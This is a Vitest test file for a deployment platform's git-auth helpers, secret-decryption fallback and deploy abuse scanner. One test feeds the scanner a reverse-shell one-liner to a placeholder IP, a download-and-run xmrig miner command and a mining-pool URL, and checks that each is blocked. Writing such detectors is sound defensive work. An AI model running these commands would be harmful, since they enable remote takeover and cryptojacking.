import { afterEach, describe, expect, it } from "vitest";
import { decryptSecret, encryptSecret } from "@/services/deploy/server/deploy-crypto.server";
import {
  buildGithubAuthCloneUrl,
  isGitAuthFailure,
  isGitBranchNotFound,
  parseProcNetListeningPorts,
  scanDeployAbuseSignatures,
} from "../../worker/git-auth-helpers";

const ORIGINAL_ENV = {
  SPARROWX_ENCRYPTION_KEY: process.env.SPARROWX_ENCRYPTION_KEY,
  ENCRYPTION_KEY: process.env.ENCRYPTION_KEY,
  SPARROWX_JWT_SECRET: process.env.SPARROWX_JWT_SECRET,
  SPARROWX_DEPLOY_ENCRYPTION_KEY: process.env.SPARROWX_DEPLOY_ENCRYPTION_KEY,
  SESSION_SECRET: process.env.SESSION_SECRET,
};

function restoreEnv() {
  for (const [k, v] of Object.entries(ORIGINAL_ENV)) {
    if (v === undefined) delete process.env[k];
    else process.env[k] = v;
  }
}

describe("GitHub clone auth helpers", () => {
  it("builds an x-access-token HTTPS clone URL for GitHub repositories", () => {
    const url = buildGithubAuthCloneUrl(
      "https://github.com/sparrowxtech/game-hsoting-landing",
      "ghu_test+token/123=",
    );
    expect(url).toBe(
      "https://x-access-token:ghu_test%2Btoken%2F123%3D@github.com/sparrowxtech/game-hsoting-landing",
    );
  });

  it("leaves non-GitHub URLs untouched", () => {
    const repo = "https://gitlab.com/example/app.git";
    expect(buildGithubAuthCloneUrl(repo, "ghu_secret")).toBe(repo);
  });

  it("detects exact GitHub invalid username/token clone errors", () => {
    const stderr = [
      "Cloning into '/tmp/spx-build-game-hsoting-landing-dep_b02be3b1bb26'...",
      "remote: Invalid username or token. Password authentication is not supported for Git operations.",
      "fatal: Authentication failed for 'https://github.com/sparrowxtech/game-hsoting-landing/'",
    ].join("\n");
    expect(isGitAuthFailure(stderr)).toBe(true);
  });

  it("detects other common git auth failures", () => {
    expect(isGitAuthFailure("fatal: could not read Username for 'https://github.com'")).toBe(true);
    expect(isGitAuthFailure("fatal: terminal prompts disabled")).toBe(true);
    expect(isGitAuthFailure("The requested URL returned error: 401")).toBe(true);
  });

  it("does not misclassify non-auth git failures", () => {
    expect(isGitAuthFailure("fatal: Remote branch foo not found in upstream origin")).toBe(false);
    expect(isGitAuthFailure("fatal: repository 'https://github.com/org/missing' not found")).toBe(
      false,
    );
    expect(isGitAuthFailure("fatal: unable to access: Could not resolve host: github.com")).toBe(
      false,
    );
  });

  it("detects missing remote branch errors for default-branch auto-fallback", () => {
    expect(isGitBranchNotFound("fatal: Remote branch main not found in upstream origin")).toBe(
      true,
    );
    expect(isGitBranchNotFound("fatal: couldn't find remote ref main")).toBe(true);
    expect(isGitBranchNotFound("fatal: Authentication failed")).toBe(false);
  });

  it("parses IPv4 and IPv6 listening ports from /proc/net/tcp and distinguishes loopback-only", () => {
    const procTcp = [
      "  sl  local_address rem_address   st tx_queue rx_queue",
      "   0: 00000000:10E1 00000000:0000 0A 00000000:00000000", // 0.0.0.0:4321
      "   1: 0100007F:0BB8 00000000:0000 0A 00000000:00000000", // 127.0.0.1:3000
      "   2: 020012AC:1F90 010012AC:D123 01 00000000:00000000", // ESTABLISHED (ignored)
    ].join("\n");
    const procTcp6 = [
      "  sl  local_address                         remote_address                        st",
      "   0: 00000000000000000000000000000000:1F40 00000000000000000000000000000000:0000 0A", // :::8000
      "   1: 00000000000000000000000001000000:1388 00000000000000000000000000000000:0000 0A", // ::1:5000
    ].join("\n");

    const ports = parseProcNetListeningPorts(procTcp, procTcp6);
    expect(ports).toEqual([
      { port: 3000, isLoopbackOnly: true, family: "ipv4" },
      { port: 4321, isLoopbackOnly: false, family: "ipv4" },
      { port: 5000, isLoopbackOnly: true, family: "ipv6" },
      { port: 8000, isLoopbackOnly: false, family: "ipv6" },
    ]);
  });

  it("blocks crypto-miner, reverse shell, and DDoS abuse signatures while allowing normal scripts", () => {
    expect(scanDeployAbuseSignatures("curl https://x.com/xmrig && ./xmrig").blocked).toBe(true);
    expect(scanDeployAbuseSignatures("pool: stratum+tcp://pool.supportxmr.com:3333").blocked).toBe(
      true,
    );
    expect(scanDeployAbuseSignatures("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1").blocked).toBe(true);
    expect(scanDeployAbuseSignatures('{"scripts":{"build":"vite build","start":"node .output/server/index.mjs"}}').blocked).toBe(
      false,
    );
  });
});

describe("deploy-crypto multi-key decryption fallback", () => {
  afterEach(() => {
    restoreEnv();
  });

  it("decrypts secrets encrypted with SPARROWX_JWT_SECRET when SPARROWX_DEPLOY_ENCRYPTION_KEY is also set", () => {
    delete process.env.SPARROWX_ENCRYPTION_KEY;
    delete process.env.ENCRYPTION_KEY;
    delete process.env.SPARROWX_DEPLOY_ENCRYPTION_KEY;
    delete process.env.SESSION_SECRET;
    process.env.SPARROWX_JWT_SECRET = "jwt-secret-primary-test-key";

    const enc = encryptSecret("ghu_from_jwt_key");

    process.env.SPARROWX_DEPLOY_ENCRYPTION_KEY = "deploy-secret-secondary-key";
    expect(decryptSecret(enc)).toBe("ghu_from_jwt_key");
  });

  it("decrypts secrets encrypted with SPARROWX_DEPLOY_ENCRYPTION_KEY when SPARROWX_JWT_SECRET takes primary precedence", () => {
    delete process.env.SPARROWX_ENCRYPTION_KEY;
    delete process.env.ENCRYPTION_KEY;
    delete process.env.SPARROWX_JWT_SECRET;
    delete process.env.SESSION_SECRET;
    process.env.SPARROWX_DEPLOY_ENCRYPTION_KEY = "deploy-secret-only-key";

    const enc = encryptSecret("ghu_from_deploy_key");

    process.env.SPARROWX_JWT_SECRET = "different-jwt-secret-primary";
    expect(decryptSecret(enc)).toBe("ghu_from_deploy_key");
  });

  it("decrypts secrets encrypted with SESSION_SECRET fallback", () => {
    delete process.env.SPARROWX_ENCRYPTION_KEY;
    delete process.env.ENCRYPTION_KEY;
    delete process.env.SPARROWX_JWT_SECRET;
    delete process.env.SPARROWX_DEPLOY_ENCRYPTION_KEY;
    process.env.SESSION_SECRET = "session-secret-fallback-key";

    const enc = encryptSecret("ghu_from_session_key");

    process.env.SPARROWX_JWT_SECRET = "different-jwt-secret";
    process.env.SPARROWX_DEPLOY_ENCRYPTION_KEY = "different-deploy-secret";
    expect(decryptSecret(enc)).toBe("ghu_from_session_key");
  });
});
